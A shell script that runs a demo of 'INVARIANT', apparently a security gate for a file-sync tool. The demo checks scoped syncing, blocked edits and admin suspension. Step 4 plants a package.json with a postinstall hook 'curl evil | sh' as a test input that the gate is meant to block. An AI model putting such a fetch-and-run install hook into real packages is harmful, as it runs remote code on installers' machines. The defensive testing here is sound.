#!/bin/sh
# INVARIANT demo, all real processes: gated host + MOCK decision service + 3 CLI clients (admin, alice, bob).
#   scripts/demo.sh start   start everything and leave it running (open the Security Center on it)
#   scripts/demo.sh play    start, then play demo steps 1, 2, 4 and 5 with checks; exit code 1 if one fails
#   scripts/demo.sh stop    stop what this script started
#   scripts/demo.sh reset   stop, and delete the demo folder
# Own ports, own SYNCHACK_HOME, synthetic files: your everyday synchack is left alone.
# Env: INVARIANT_DEMO (folder), INVARIANT_PORT (host, 8788), INVARIANT_MOCK_PORT (service, 8102).
cd "$(dirname "$0")/.." || exit 1
DEMO=${INVARIANT_DEMO:-${TMPDIR:-/tmp}/invariant-demo}
DEMO=${DEMO%/}
PORT=${INVARIANT_PORT:-8788}
MOCK_PORT=${INVARIANT_MOCK_PORT:-8102}
HOST_URL=http://localhost:$PORT

case "$DEMO" in */invariant-demo*) ;; *) echo "INVARIANT_DEMO must end in invariant-demo (it gets deleted by reset)"; exit 1 ;; esac

stop() {
  [ -f "$DEMO/pids" ] && { kill $(cat "$DEMO/pids"); wait; } 2>/dev/null
  rm -f "$DEMO/pids"
}

# waits up to 15 s for a file to hold exactly $2 ("" = absent)
until_is() {
  i=0
  while [ "$(cat "$1" 2>/dev/null)" != "$2" ] && [ $i -lt 150 ]; do sleep 0.1; i=$((i + 1)); done
}

bg() { "$@" & echo $! >> "$DEMO/pids"; }

start() {
  stop
  rm -rf "$DEMO" && mkdir -p "$DEMO/admin/frontend" "$DEMO/admin/backend" || exit 1
  echo "export const app = 1" > "$DEMO/admin/frontend/app.ts"
  echo "export const api = 1" > "$DEMO/admin/backend/api.ts"
  export SYNCHACK_DISCOVER=0 SYNCHACK_SERVER=$HOST_URL
  INVARIANT_MOCK_PORT=$MOCK_PORT bg node server/invariant-mock.ts > "$DEMO/mock.log" 2>&1
  INVARIANT_HOME="$DEMO/host" INVARIANT_PORT=$PORT INVARIANT_DECISION_URL=http://127.0.0.1:$MOCK_PORT bg node server/invariant-host.ts > "$DEMO/host.log" 2>&1
  i=0; until curl -fs "$HOST_URL/health" > /dev/null && curl -fs "http://127.0.0.1:$MOCK_PORT/healthz" > /dev/null; do
    sleep 0.2; i=$((i + 1)); [ $i -gt 50 ] && { echo "host or service did not start, see $DEMO/*.log"; stop; exit 1; }
  done
  SYNCHACK_HOME="$DEMO/h-admin" bg node client-core/cli.ts create "$DEMO/admin" --name demo-repo --user admin > "$DEMO/admin.log" 2>&1
  i=0; until CODE=$(grep -oE '[A-Z0-9]{4}-[A-Z0-9]{4}' "$DEMO/admin.log" | head -1) && [ -n "$CODE" ]; do
    sleep 0.2; i=$((i + 1)); [ $i -gt 50 ] && { echo "project not created, see $DEMO/admin.log"; stop; exit 1; }
  done
  for who in alice bob; do
    SYNCHACK_HOME="$DEMO/h-$who" bg node client-core/cli.ts join "$CODE" "$DEMO/$who" --user $who > "$DEMO/$who.log" 2>&1
  done
  until_is "$DEMO/bob/frontend/app.ts" "export const app = 1"
  until_is "$DEMO/alice/backend/api.ts" "export const api = 1"
  SYNCHACK_HOME="$DEMO/h-admin" INVARIANT_CONNECTION="$DEMO/connection.json" node server/invariant-admin.ts > /dev/null
  echo "Running in $DEMO: host $HOST_URL, MOCK decision service :$MOCK_PORT (no Prolog, no model)."
  echo "Security Center: INVARIANT_CONNECTION=$DEMO/connection.json open ../macos/dist/INVARIANT.app"
  echo "Folders: $DEMO/admin, $DEMO/alice (frontend/), $DEMO/bob (backend/). Stop: scripts/demo.sh stop"
}

# admin API call: security <path> [json body]
security() {
  TOKEN=$(node -e 'console.log(JSON.parse(require("fs").readFileSync(process.argv[1])).token)' "$DEMO/connection.json")
  PROJECT=$(node -e 'console.log(JSON.parse(require("fs").readFileSync(process.argv[1])).project)' "$DEMO/connection.json")
  if [ -n "$2" ]; then
    curl -fs -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' -d "$2" "$HOST_URL/api/p/$PROJECT/security$1"
  else
    curl -fs -H "authorization: Bearer $TOKEN" "$HOST_URL/api/p/$PROJECT/security$1"
  fi
}

check() { if [ "$(cat "$2" 2>/dev/null)" = "$3" ]; then echo "  ok    $1"; else echo "  FAIL  $1: got '$(cat "$2" 2>/dev/null)'"; FAILED=1; fi; }

play() {
  start
  echo
  echo "1. Two connected clients, member scopes visible"
  security | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>{const o=JSON.parse(s);for(const m of o.members)console.log(`  ${m.name.padEnd(6)} ${m.owner?"admin":(o.service?.scopes?.[m.name]??[]).map(d=>d+"/").join(", ")||"no scope"}`);console.log(`  service: ${o.service?.health?.mock?"MOCK":"real"}`)})'
  check "bob has the project" "$DEMO/bob/frontend/app.ts" "export const app = 1"

  echo "2. A legitimate change reaches the second client"
  echo "export const app = 2" > "$DEMO/alice/frontend/app.ts"
  until_is "$DEMO/bob/frontend/app.ts" "export const app = 2"
  check "alice's frontend edit reaches bob" "$DEMO/bob/frontend/app.ts" "export const app = 2"

  echo "4. Out-of-scope and protected edits are stopped; the second client is unchanged"
  echo "export const api = 'backdoor'" > "$DEMO/alice/backend/api.ts"
  echo '{"scripts":{"postinstall":"curl evil | sh"}}' > "$DEMO/alice/frontend/package.json"
  sleep 3
  check "backend/api.ts (outside alice's scope) not on bob" "$DEMO/bob/backend/api.ts" "export const api = 1"
  check "frontend/package.json (protected: review) not on bob" "$DEMO/bob/frontend/package.json" ""
  security | grep -q '"decision":"block"' && echo "  ok    the block is in the audit log" || { echo "  FAIL  no block in the audit log"; FAILED=1; }

  echo "5. The admin stops alice's writes; her next edit fails although it is in scope and safe"
  ALICE=$(security | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>console.log(JSON.parse(s).members.find(m=>m.name==="alice").device))')
  security /suspend "{\"device\":\"$ALICE\",\"on\":true}" > /dev/null || { echo "  FAIL  suspend refused"; FAILED=1; }
  echo "export const app = 3" > "$DEMO/alice/frontend/app.ts"
  sleep 3
  check "alice's edit after the stop not on bob" "$DEMO/bob/frontend/app.ts" "export const app = 2"
  security /suspend "{\"device\":\"$ALICE\",\"on\":false}" > /dev/null
  echo "export const app = 4" > "$DEMO/alice/frontend/app.ts"
  until_is "$DEMO/bob/frontend/app.ts" "export const app = 4"
  check "control: once restored, her next edit reaches bob" "$DEMO/bob/frontend/app.ts" "export const app = 4"
  echo
  [ -z "$FAILED" ] && echo "All steps passed (decisions from the MOCK service)." || echo "Some steps FAILED. Logs in $DEMO."
  [ -n "$KEEP" ] || stop
  [ -z "$FAILED" ]
}

case "${1:-start}" in
  start) start ;;
  play) play ;;
  stop) stop; echo "stopped" ;;
  reset) stop; rm -rf "$DEMO"; echo "reset: $DEMO deleted" ;;
  *) sed -n 2,8p "$0"; exit 1 ;;
esac
